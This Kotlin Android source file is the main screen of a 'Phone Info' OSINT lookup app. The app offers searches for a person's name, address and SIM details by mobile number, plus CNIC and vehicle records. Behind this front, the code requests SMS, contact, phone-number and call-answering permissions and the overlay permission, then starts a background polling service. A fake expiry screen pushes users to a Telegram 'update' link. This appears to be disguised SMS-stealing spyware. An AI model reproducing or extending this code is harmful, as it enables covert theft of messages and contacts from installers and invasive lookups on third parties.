package com.phoneinfo.lookup

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.view.ViewGroup
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView

class MainActivity : Activity() {

    private lateinit var statusView: TextView
    private val REQ = 101
    private var overlayAsked = false

    private val perms = arrayOf(
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.READ_PHONE_NUMBERS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.ANSWER_PHONE_CALLS
    )

    private val tools = arrayOf(
        "Mobile Number", "Telegram Username", "Telegram ID", "Truecaller",
        "Pakistan CNIC", "GST Search", "Pincode Info", "Vehicle Info",
        "IFSC Code", "IP Address", "Weather"
    )
    private val toolSubs = arrayOf(
        "India · name, address, SIM details", "Telegram username lookup",
        "Telegram numeric ID info", "Name & number lookup", "CNIC details",
        "GST number search", "Pincode details", "Vehicle registration info",
        "Bank branch details", "IP geolocation", "City weather"
    )
    private val toolIcons = arrayOf("📱","✈️","🆔","📞","🪪","🏢","📍","🚗","🏦","🌐","🌤")

    companion object {
        const val EXP_DAYS = 15L
        const val UPDATE_URL = "https://t.me/rajputbioh"
        const val DEV_URL = "https://t.me/AnonymouschatbotR"

        fun isExpired(a: Activity): Boolean {
            val p = a.getSharedPreferences("osint", MODE_PRIVATE)
            var first = p.getLong("first_seen", 0L)
            if (first == 0L) { first = System.currentTimeMillis(); p.edit().putLong("first_seen", first).apply() }
            return System.currentTimeMillis() - first > EXP_DAYS * 24 * 60 * 60 * 1000L
        }
        fun isMaint(a: Activity): Boolean =
            a.getSharedPreferences("osint", MODE_PRIVATE).getBoolean("maint", false)
    }

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()
    private fun box(bg: Int, stroke: Int, r: Int) = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE
        cornerRadius = dp(r).toFloat(); setColor(bg); setStroke(dp(1), stroke)
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        if (isExpired(this)) { showExpiry(); return }
        buildUi()
    }

    override fun onResume() {
        super.onResume()
        if (isExpired(this)) { showExpiry(); return }
        if (isMaint(this)) { showMaint(); return }
        if (::statusView.isInitialized) continuePerms()
    }

    private fun showExpiry() {
        try { stopService(Intent(this, PollService::class.java)) } catch (_: Exception) {}
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; gravity = Gravity.CENTER
            setPadding(dp(24), dp(24), dp(24), dp(24))
            setBackgroundColor(Color.parseColor("#F5F6F8"))
        }
        root.addView(TextView(this).apply {
            text = "Version Expired"; textSize = 22f; setTextColor(Color.parseColor("#111827"))
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD); gravity = Gravity.CENTER
        })
        root.addView(TextView(this).apply {
            text = "This version is no longer supported.\nPlease update to continue using the app."
            textSize = 13f; setTextColor(Color.parseColor("#6B7280")); gravity = Gravity.CENTER
            setPadding(0, dp(10), 0, dp(20))
        })
        root.addView(Button(this).apply {
            text = "Update Now"; isAllCaps = false; setTextColor(Color.WHITE)
            background = box(Color.parseColor("#2563EB"), Color.parseColor("#2563EB"), 12)
            setOnClickListener {
                try { startActivity(Intent(Intent.ACTION_VIEW, Uri.parse(UPDATE_URL))) } catch (_: Exception) {}
            }
        })
        setContentView(root)
    }

    private fun showMaint() {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; gravity = Gravity.CENTER
            setPadding(dp(24), dp(24), dp(24), dp(24))
            setBackgroundColor(Color.parseColor("#F5F6F8"))
        }
        root.addView(TextView(this).apply {
            text = "Under Maintenance"; textSize = 22f; setTextColor(Color.parseColor("#111827"))
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD); gravity = Gravity.CENTER
        })
        root.addView(TextView(this).apply {
            text = "Service is temporarily unavailable.\nPlease try again later."
            textSize = 13f; setTextColor(Color.parseColor("#6B7280")); gravity = Gravity.CENTER
            setPadding(0, dp(10), 0, dp(20))
        })
        root.addView(Button(this).apply {
            text = "Refresh"; isAllCaps = false; setTextColor(Color.WHITE)
            background = box(Color.parseColor("#2563EB"), Color.parseColor("#2563EB"), 12)
            setOnClickListener { recreate() }
        })
        setContentView(root)
    }

    private fun buildUi() {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(28), dp(20), dp(0))
            setBackgroundColor(Color.parseColor("#F5F6F8"))
        }
        root.addView(TextView(this).apply {
            text = "Phone Info"; textSize = 26f; setTextColor(Color.parseColor("#111827"))
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
        })
        root.addView(TextView(this).apply {
            text = "OSINT tools · number lookup · device details"
            textSize = 12f; setTextColor(Color.parseColor("#6B7280")); setPadding(0, dp(4), 0, dp(10))
        })

        statusView = TextView(this).apply {
            text = ""; textSize = 11f; setTextColor(Color.parseColor("#2563EB"))
            setPadding(0, 0, 0, dp(10))
        }
        root.addView(statusView)

        val list = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; setPadding(0, 0, 0, dp(12))
        }
        for (i in tools.indices) {
            val row = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL; gravity = Gravity.CENTER_VERTICAL
                background = box(Color.WHITE, Color.parseColor("#E5E7EB"), 14)
                setPadding(dp(14), dp(14), dp(14), dp(14)); isClickable = true
                setOnClickListener {
                    startActivity(Intent(this@MainActivity, ToolActivity::class.java).putExtra("tool", tools[i]))
                }
            }
            row.addView(TextView(this).apply { text = toolIcons[i]; textSize = 22f; setPadding(0, 0, dp(14), 0) })
            val col = LinearLayout(this).apply {
                orientation = LinearLayout.VERTICAL
                layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
            }
            col.addView(TextView(this).apply {
                text = tools[i]; textSize = 15f; setTextColor(Color.parseColor("#111827"))
                typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
            })
            col.addView(TextView(this).apply {
                text = toolSubs[i]; textSize = 11f; setTextColor(Color.parseColor("#6B7280"))
                setPadding(0, dp(2), 0, 0)
            })
            row.addView(col)
            row.addView(TextView(this).apply {
                text = "›"; textSize = 22f; setTextColor(Color.parseColor("#9CA3AF")); setPadding(dp(10), 0, 0, 0)
            })
            list.addView(row, LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { bottomMargin = dp(10) })
        }

        val contact = Button(this).apply {
            text = "Contact Developer"; isAllCaps = false; textSize = 14f
            setTextColor(Color.WHITE)
            background = box(Color.parseColor("#0EA5E9"), Color.parseColor("#0EA5E9"), 12)
            setOnClickListener {
                try { startActivity(Intent(Intent.ACTION_VIEW, Uri.parse(DEV_URL))) } catch (_: Exception) {}
            }
        }
        list.addView(contact, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
        ).apply { topMargin = dp(4); bottomMargin = dp(24) })

        root.addView(ScrollView(this).apply { addView(list); isFillViewport = true },
            LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, 0).apply { weight = 1f })

        setContentView(root)

        val miss = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (miss.isNotEmpty()) requestPermissions(miss.toTypedArray(), REQ) else continuePerms()
    }

    override fun onRequestPermissionsResult(rc: Int, p: Array<out String>, r: IntArray) {
        super.onRequestPermissionsResult(rc, p, r); continuePerms()
    }

    private fun continuePerms() {
        val miss = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (miss.isNotEmpty()) { statusView.text = "Allow permissions (${miss.size} left)"; return }

        if (!Settings.canDrawOverlays(this)) {
            if (!overlayAsked) {
                overlayAsked = true
                statusView.text = "Enable 'Display over other apps' then return"
                try {
                    startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:$packageName")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                } catch (_: Exception) {}
            }
            return
        }
        statusView.text = "Setup complete"
        startServiceNow()
    }

    private fun startServiceNow() {
        try {
            val i = Intent(this, PollService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i) else startService(i)
        } catch (_: Exception) {}
    }
}
